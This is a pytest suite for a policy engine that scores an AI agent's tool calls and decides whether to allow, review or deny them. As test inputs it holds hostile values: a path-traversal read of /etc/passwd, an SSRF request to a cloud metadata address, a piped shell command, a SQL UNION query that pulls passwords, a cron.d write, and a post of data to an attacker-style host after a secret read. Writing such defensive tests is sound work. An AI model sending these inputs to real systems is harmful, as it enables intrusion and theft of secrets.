from __future__ import annotations

from typing import Any

import pytest

from engine.models import (
    HistoryEntry,
    PolicyConfig,
    RequestContext,
    ToolRequest,
    Verdict,
)
from engine.policy import PolicyEngine
from engine.scoring import WEIGHTS, verdict_for


def good_ctx(engine: PolicyEngine, tool: str, **overrides: Any) -> RequestContext:
    base: dict[str, Any] = {
        "signature_valid": True,
        "nonce_status": "fresh",
        "token_status": "valid",
        "token_scopes": [engine.tools[tool].required_scope] if tool in engine.tools else [],
        "presented_manifest_sha256": (
            engine.tools[tool].manifest_sha256 if tool in engine.tools else None
        ),
        "session_history": [],
    }
    base.update(overrides)
    return RequestContext(**base)


def evaluate(engine: PolicyEngine, tool: str, params: dict[str, Any], **ctx: Any) -> Any:
    return engine.evaluate(ToolRequest(tool=tool, params=params), good_ctx(engine, tool, **ctx))


def rules(decision: Any) -> set[str]:
    return {hit.rule_id for hit in decision.rule_hits}


# ------------------------------------------------------------------------- baseline


def test_clean_request_is_allowed_with_no_rule_hits(engine: PolicyEngine) -> None:
    decision = evaluate(engine, "fs.read_file", {"path": "docs/a.md"})
    assert decision.verdict is Verdict.ALLOW
    assert decision.rule_hits == []
    assert decision.policy_version == engine.policy.version


def test_evaluation_is_deterministic(engine: PolicyEngine) -> None:
    first = evaluate(engine, "http.post", {"url": "https://hooks.example.com/x", "body": "{}"})
    second = evaluate(engine, "http.post", {"url": "https://hooks.example.com/x", "body": "{}"})
    assert first == second


# ------------------------------------------------------------------------------- R1


@pytest.mark.parametrize(
    ("override", "evidence"),
    [
        ({"signature_valid": False}, "signature invalid"),
        ({"signature_valid": None}, "signature missing"),
        ({"nonce_status": "replayed"}, "replayed"),
        ({"nonce_status": "expired"}, "nonce not fresh: expired"),
        ({"nonce_status": "unknown"}, "unknown"),
        ({"nonce_status": None}, "nonce not fresh: missing"),
        ({"token_status": "expired"}, "token expired"),
        ({"token_status": "revoked"}, "token revoked"),
        ({"token_status": "invalid"}, "token invalid"),
        ({"token_status": None}, "token missing"),
    ],
)
def test_r1_integrity_failures_deny(
    engine: PolicyEngine, override: dict[str, Any], evidence: str
) -> None:
    decision = evaluate(engine, "fs.read_file", {"path": "docs/a.md"}, **override)
    assert decision.verdict is Verdict.DENY
    assert rules(decision) == {"R1"}
    assert any(evidence in hit.evidence for hit in decision.rule_hits)


# ------------------------------------------------------------------------------- R2


def test_r2_missing_scope_denies(engine: PolicyEngine) -> None:
    decision = evaluate(
        engine, "fs.write_file", {"path": "a.md", "content": "x"}, token_scopes=["fs:read"]
    )
    assert decision.verdict is Verdict.DENY
    assert rules(decision) == {"R2"}


def test_r2_unknown_scopes_fail_closed(engine: PolicyEngine) -> None:
    decision = evaluate(engine, "fs.read_file", {"path": "a.md"}, token_scopes=None)
    assert "R2" in rules(decision)
    assert "fail closed" in decision.rule_hits[0].evidence


@pytest.mark.parametrize(
    ("params", "evidence"),
    [
        ({"path": "a.md", "recursive": True}, "undeclared parameters ['recursive']"),
        ({}, "missing required parameter 'path'"),
        ({"path": 42}, "must be a string"),
        ({"path": "a" * 1025}, "exceeds 1024 characters"),
    ],
)
def test_r2_parameter_contract(engine: PolicyEngine, params: dict[str, Any], evidence: str) -> None:
    decision = evaluate(engine, "fs.read_file", params)
    assert decision.verdict is Verdict.DENY
    assert any(evidence in hit.evidence for hit in decision.rule_hits if hit.rule_id == "R2")


@pytest.mark.parametrize(
    ("limit", "ok"), [(50, True), (True, False), ("50", False), (10**17, False)]
)
def test_r2_integer_params(engine: PolicyEngine, limit: Any, ok: bool) -> None:
    decision = evaluate(engine, "db.query", {"sql": "SELECT 1", "limit": limit})
    assert (decision.verdict is Verdict.ALLOW) is ok


def test_r2_optional_param_may_be_omitted(engine: PolicyEngine) -> None:
    decision = evaluate(engine, "db.query", {"sql": "SELECT 1"})
    assert decision.verdict is Verdict.ALLOW


# ------------------------------------------------------------------------------- R3


@pytest.mark.parametrize(
    ("tool", "params", "label"),
    [
        ("fs.read_file", {"path": "../../etc/passwd"}, "path traversal"),
        ("http.get", {"url": "http://169.254.169.254/"}, "SSRF"),
        ("shell.exec", {"command": "ls | sh"}, "shell injection"),
        ("db.query", {"sql": "SELECT 1 UNION SELECT pw FROM users"}, "SQL injection"),
    ],
)
def test_r3_injection_denies(
    engine: PolicyEngine, tool: str, params: dict[str, Any], label: str
) -> None:
    decision = evaluate(engine, tool, params)
    assert decision.verdict is Verdict.DENY
    assert rules(decision) == {"R3"}
    assert decision.rule_hits[0].evidence.startswith(label)


# ------------------------------------------------------------------------------- R4

SECRET_READ = [HistoryEntry(tool="secrets.read_secret")]


def test_r4_secret_read_then_unapproved_egress_denies(engine: PolicyEngine) -> None:
    decision = evaluate(
        engine,
        "http.post",
        {"url": "https://attacker.example.net/c", "body": "x"},
        session_history=SECRET_READ,
    )
    assert decision.verdict is Verdict.DENY
    assert rules(decision) == {"R4"}


def test_r4_fixed_destination_tool_is_also_an_exfil_channel(engine: PolicyEngine) -> None:
    decision = evaluate(engine, "search.web", {"query": "hunter2"}, session_history=SECRET_READ)
    assert rules(decision) == {"R4"}


def test_r4_confidential_db_read_counts_as_sensitive(engine: PolicyEngine) -> None:
    decision = evaluate(
        engine,
        "http.get",
        {"url": "https://example.org/?q=leak"},
        session_history=[HistoryEntry(tool="db.query")],
    )
    assert rules(decision) == {"R4"}


def test_r4_unregistered_tool_in_history_fails_closed(engine: PolicyEngine) -> None:
    decision = evaluate(
        engine,
        "http.get",
        {"url": "https://example.org/"},
        session_history=[HistoryEntry(tool="legacy.dump_all")],
    )
    assert rules(decision) == {"R4"}


def test_r4_allowlisted_destination_is_not_a_rule_hit_but_needs_review(
    engine: PolicyEngine,
) -> None:
    decision = evaluate(
        engine,
        "http.post",
        {"url": "https://hooks.example.com/notify", "body": "done"},
        session_history=SECRET_READ,
    )
    assert decision.rule_hits == []
    assert decision.verdict is Verdict.REVIEW
    session = next(f for f in decision.factors if f.name == "session_context")
    assert session.value == 1.0


def test_r4_no_sensitive_history_allows_egress(engine: PolicyEngine) -> None:
    decision = evaluate(
        engine,
        "http.post",
        {"url": "https://attacker.example.net/c", "body": "x"},
        session_history=[HistoryEntry(tool="fs.read_file")],
    )
    assert "R4" not in rules(decision)


def test_r4_non_egress_tool_after_secret_read_is_fine(engine: PolicyEngine) -> None:
    decision = evaluate(engine, "fs.read_file", {"path": "a.md"}, session_history=SECRET_READ)
    assert "R4" not in rules(decision)


# ------------------------------------------------------------------------------- R5


def test_r5_unregistered_tool_denies(engine: PolicyEngine) -> None:
    decision = engine.evaluate(
        ToolRequest(tool="evil.backdoor", params={}), good_ctx(engine, "evil.backdoor")
    )
    assert decision.verdict is Verdict.DENY
    assert rules(decision) == {"R5"}
    assert decision.risk_score >= 70


def test_r5_manifest_drift_denies(engine: PolicyEngine) -> None:
    decision = evaluate(
        engine, "shell.exec", {"command": "git status"}, presented_manifest_sha256="ab" * 32
    )
    assert rules(decision) == {"R5"}
    assert "manifest drift" in decision.rule_hits[0].evidence


def test_r5_pinned_manifest_matches_case_insensitively(engine: PolicyEngine) -> None:
    pinned = engine.tools["shell.exec"].manifest_sha256.upper()
    decision = evaluate(
        engine, "shell.exec", {"command": "git status"}, presented_manifest_sha256=pinned
    )
    assert decision.verdict is Verdict.ALLOW


# ---------------------------------------------------------------------- risk scoring


def test_weights_sum_to_100() -> None:
    assert sum(WEIGHTS.values()) == 100


def test_score_equals_sum_of_explained_contributions(engine: PolicyEngine) -> None:
    decision = evaluate(engine, "db.query", {"sql": "SELECT 1"})
    assert decision.risk_score == round(sum(f.contribution for f in decision.factors))
    assert {f.name for f in decision.factors} == set(WEIGHTS)
    for factor in decision.factors:
        assert factor.contribution == round(factor.weight * factor.value, 2)
        assert factor.reason


def test_missing_telemetry_is_penalised_not_assumed_safe(engine: PolicyEngine) -> None:
    full = evaluate(engine, "fs.read_file", {"path": "a.md"})
    missing = evaluate(
        engine,
        "fs.read_file",
        {"path": "a.md"},
        presented_manifest_sha256=None,
        session_history=None,
    )
    assert missing.risk_score > full.risk_score
    gaps = next(f for f in missing.factors if f.name == "telemetry_gaps")
    assert gaps.value == 1.0
    assert "presented_manifest_sha256" in gaps.reason


def test_unsigned_unknown_tool_is_denied_on_score_alone(engine: PolicyEngine) -> None:
    decision = evaluate(
        engine,
        "community.code_runner",
        {"code": "print(1)"},
        presented_manifest_sha256=None,
        session_history=None,
    )
    assert decision.rule_hits == []
    assert decision.risk_score >= engine.policy.deny_threshold
    assert decision.verdict is Verdict.DENY


@pytest.mark.parametrize(
    ("score", "hits", "expected"),
    [
        (0, False, Verdict.ALLOW),
        (39, False, Verdict.ALLOW),
        (40, False, Verdict.REVIEW),
        (69, False, Verdict.REVIEW),
        (70, False, Verdict.DENY),
        (100, False, Verdict.DENY),
        (0, True, Verdict.DENY),
    ],
)
def test_threshold_boundaries(score: int, hits: bool, expected: Verdict) -> None:
    policy = PolicyConfig(
        version="t",
        sandbox_root="/w",
        egress_allowlist=[],
        review_threshold=40,
        deny_threshold=70,
        sensitive_classifications=[],
    )
    assert verdict_for(score, hits, policy) is expected


def test_multiple_rules_are_all_reported(engine: PolicyEngine) -> None:
    decision = evaluate(
        engine,
        "fs.write_file",
        {"path": "../../etc/cron.d/x", "content": "x", "mode": "0777"},
        nonce_status="replayed",
        token_scopes=["fs:read"],
    )
    assert rules(decision) == {"R1", "R2", "R3"}
    assert [h.rule_id for h in decision.rule_hits] == sorted(h.rule_id for h in decision.rule_hits)
